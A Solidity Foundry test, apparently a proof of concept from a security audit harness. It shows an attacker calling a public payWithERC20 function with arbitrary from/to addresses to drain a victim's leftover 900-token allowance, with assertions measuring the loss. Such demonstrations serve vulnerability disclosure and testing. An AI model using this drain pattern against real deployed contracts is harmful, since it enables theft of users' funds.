// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9104_L06_r2 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
    }

    function _setupVictim() private {
        mockToken.mint(victim, 5000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
        // normal protocol usage: top up 100, leaving 900 residual allowance
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupProtocol();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupVictim();

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);
        uint256 residual = mockToken.allowance(victim, address(blueprint));
        assertEq(residual, 900e18, "expected residual allowance");

        // Attacker abuses the public payWithERC20 with arbitrary from/to to spend
        // the victim's residual allowance to the attacker.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), residual, victim, attacker);

        uint256 attackerGain = mockToken.balanceOf(attacker) - attackerBefore;
        uint256 victimLoss = victimBefore - mockToken.balanceOf(victim);

        _impact("victim_loss", victimLoss);
        _impact("attacker_gain", attackerGain);

        assertEq(attackerGain, 900e18, "attacker did not drain allowance");
        assertEq(victimLoss, 900e18, "victim did not lose funds");
    }
}
